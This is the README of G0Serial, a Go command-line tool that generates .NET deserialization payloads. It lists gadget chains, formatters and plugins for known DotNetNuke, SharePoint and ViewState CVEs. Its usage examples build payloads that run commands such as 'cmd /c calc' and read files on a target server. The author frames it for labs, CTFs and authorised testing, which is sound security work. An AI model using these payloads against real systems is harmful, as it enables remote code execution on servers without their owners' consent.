# G0Serial

```
  ___   ___   ___  ____  ____  ____    __    __
 / __) / _ \ / __)( ___)(  _ \(_  _)  /__\  (  )
( (_-.( (_) )\__ \ )__)  )   / _)(_  /(__)\  )(__
 \___/ \___/ (___/(____)(_)\_)(____)(__)(__)(____)

             G0Serial  ::  by xwpd
```

G0Serial generates deserialization payloads for .NET applications. It's written in Go, so it's one static binary that runs on Linux without Wine, Mono or an installed .NET runtime.

I started it because I got sick of Wine errors every time I needed a payload. The tool only writes bytes, the server you send them to does the executing. Command flags follow the names people already use in this space, so old muscle memory still works.

This is for labs, CTFs and tests you're allowed to run. If it's not your box or you don't have permission, don't point it at it.

---

## Why Go

I wanted one file I could copy to a box and run. `CGO_ENABLED=0` gives you that, and building for Linux is a single `GOOS`/`GOARCH` line.

The generator doesn't need a CLR. `internal/model` describes the object graph, `internal/formatter` writes the bytes, so a new gadget usually leaves the formatters alone. Public .NET research and the specs in Credits were my reference while writing it.

---

## Install

Build from source needs Go 1.22 or newer. The binary itself has no runtime dependencies, but the target app still needs the assemblies the chosen gadget uses (PresentationFramework for ObjectDataProvider, for instance).

Grab a binary from [Releases](../../releases), or build it:

```bash
git clone https://github.com/xwpdx0/g0serial.git
cd g0serial

go test ./...
go build -o g0serial .

# the one I actually ship to Linux boxes
GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go build -o g0serial-linux-amd64 .
```

## Usage

Things I run most often:

```bash
./g0serial --help                        # gadgets, formatters, plugins
./g0serial --sf BinaryFormatter          # what can be used with a formatter
./g0serial --raf -f LosFormatter -c 'whoami'

# one payload, to stdout or to a file
./g0serial -g ObjectDataProvider -f Json.NET -c 'cmd /c calc'
./g0serial -g ObjectDataProvider -f Json.NET -c 'cmd /c calc' --minify --ust -o base64 > payload.txt
cat cmd.txt | ./g0serial -g ObjectDataProvider -f Json.NET -s
```

`--sf` and `--raf` are the ones I reach for when I want to see coverage for a formatter instead of picking a single chain. That's handy when you're checking what a target might accept.

Plugins own their flags, so `-p` goes first:

```bash
./g0serial -p DotNetNuke -m read_file -f win.ini
./g0serial -p SharePoint --cve CVE-2019-0604 -c 'cmd /c calc'
./g0serial -p Resx -M binaryformatter -c 'cmd /c calc' -g TypeConfuseDelegate
./g0serial -p ViewState --islegacy --generator 93D20A1B -c 'cmd /c calc' --vk HEX --va SHA1
./g0serial -p DotNetNuke --help
```

### Flags

| Flag | What it does |
|---|---|
| `-g, --gadget=NAME` | gadget chain |
| `-f, --formatter=NAME` | formatter |
| `-c, --command=CMD` | command to run on the target |
| `-s, --stdin` | read the command from stdin |
| `--rawcmd` | don't split command at the first space |
| `-o, --output=FORMAT` | `raw`, `base64` or `hex` (default `raw`) |
| `--outputpath=PATH` | save payload to a file |
| `--minify` | shrink the payload |
| `--ust` | short type names, without Version/Culture/PublicKeyToken |
| `--var, --variant=N` | variant, where the gadget has more than one |
| `-p, --plugin=NAME` | run a plugin, `-p NAME --help` shows its flags |
| `--sf, --searchformatter=NAME` | which gadgets work with a formatter |
| `--raf, --runallformatters` | try every gadget for a formatter |
| `--no-banner, -q` | hide the banner |
| `--no-color` | no ANSI codes |
| `-t, --test` | does nothing here, there's no CLR to test against |

The banner goes to stderr on purpose, so `> payload.txt` never picks it up. Colors only show up when stderr is a real terminal. For scripts, `--no-banner` and `--no-color` are there.

## What's in it

| Gadget | Formatters |
|---|---|
| `ActivitySurrogateDisableTypeCheck` | BinaryFormatter, LosFormatter, SoapFormatter, NetDataContractSerializer |
| `AxHostState` | BinaryFormatter, LosFormatter, SoapFormatter, NetDataContractSerializer |
| `ClaimsIdentity` | BinaryFormatter, LosFormatter, SoapFormatter |
| `ClaimsPrincipal` | BinaryFormatter, LosFormatter, SoapFormatter |
| `ObjectDataProvider` | Json.NET, FastJson, JavaScriptSerializer, XmlSerializer, DataContractSerializer, YamlDotNet, Xaml |
| `PSObject` | BinaryFormatter, LosFormatter, SoapFormatter, NetDataContractSerializer |
| `RolePrincipal` | BinaryFormatter, LosFormatter, Json.NET, DataContractSerializer, NetDataContractSerializer, SoapFormatter |
| `TextFormattingRunProperties` | Json.NET, BinaryFormatter, LosFormatter |
| `TypeConfuseDelegate` | BinaryFormatter, LosFormatter |
| `WindowsClaimsIdentity` | BinaryFormatter, LosFormatter, Json.NET, DataContractSerializer, NetDataContractSerializer, SoapFormatter (3 variants) |
| `WindowsIdentity` | BinaryFormatter, LosFormatter, Json.NET, DataContractSerializer, NetDataContractSerializer, SoapFormatter |

Formatters registered: `Json.NET`, `FastJson`, `JavaScriptSerializer`, `XmlSerializer`, `DataContractSerializer`, `YamlDotNet`, `Xaml`, `BinaryFormatter`, `LosFormatter`, `SoapFormatter`, `NetDataContractSerializer`.

The Json.NET output is byte-identical to the reference implementation, there's a test in `internal/formatter/jsonnet_test.go` that pins it. The NRBF writer was checked against a published stream, including the LosFormatter envelope (`FF 01 32`, 7-bit length, stream, then base64).

Plugins:

| Plugin | What it builds |
|---|---|
| `Altserialization` | HttpStaticObjectsCollection payloads |
| `ApplicationTrust` | XML for `ApplicationTrust` |
| `DotNetNuke` | CVE-2017-9822, three modes |
| `Resx` | .resx and .resources files |
| `SharePoint` | CVE-2020-1147, CVE-2019-0604, CVE-2018-8421 |
| `TransactionManagerReenlist` | payload for `TransactionManager.Reenlist` |
| `ViewState` | legacy ViewState with a known machineKey |

`Altserialization` can't do SessionStateItemCollection here because that needs a real System.Web serializer.

### Plugin flags

| Plugin | Flags you'll usually need |
|---|---|
| `Altserialization` | `-M HttpStaticObjectsCollection`, `-c CMD` |
| `ApplicationTrust` | `-c CMD`, `--minify` |
| `DotNetNuke` | `-m read_file\|write_file\|run_command`, `-f PATH`, `-u URL`, `-c CMD` |
| `Resx` | `-M indirect_resx_file\|binaryformatter\|CompiledDotResources`, `-c CMD`, `-g GADGET`, `-F PATH`, `--of PATH` |
| `SharePoint` | `--cve CVE-...`, `-c CMD`, `--useurl`, `-g GADGET` |
| `TransactionManagerReenlist` | `-c CMD` |
| `ViewState` | `--islegacy` or `--vsg HEX`, `-c CMD` or `--usp B64`, `--vk HEX`, `--va ALG`, plus `--path` and `--apppath` for the MAC modifier |

Each plugin prints its own options with `./g0serial -p NAME --help`.

## Layout

```
internal/spec        names, options, command splitting
internal/model       the object graph
internal/escape      JSON/XML escaping
internal/nrbf        BinaryFormatter wire format
internal/formatter   Json.NET, NRBF, LosFormatter, templates
internal/gadget      the chains
internal/plugin      CVE-specific payloads
internal/cli         flags, registries, output encoding
internal/ui          banner and colors
```

To add a gadget, implement `gadget.Gadget` and call `gadget.Register` in `init()`. Formatters work the same way with `formatter.Formatter`.

## Credits

I read a bunch of public material while figuring out the formats. These were the useful ones:

- [ysoserial.net](https://github.com/pwntester/ysoserial.net), the reference catalogue of .NET gadgets and formatters
- [[MS-NRBF] .NET Remoting: Binary Format Data Structure](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nrbf)
- [Microsoft Reference Source: ObjectStateFormatter](https://github.com/microsoft/referencesource/blob/master/System.Web/UI/ObjectStateFormatter.cs)
- [Metasploit Framework: dot_net_deserialization](https://github.com/rapid7/metasploit-framework/tree/master/lib/msf/util/dot_net_deserialization)
- [Soroush Dalili's blog](https://soroush.me/) and [NCC Group's research](https://www.nccgroup.com/)

The research itself belongs to the people who published it.

## License

MIT with Attribution, see [LICENSE](LICENSE). Use it, change it, ship it, build on it. Keep the credit to xwpd (@xwpdx0).
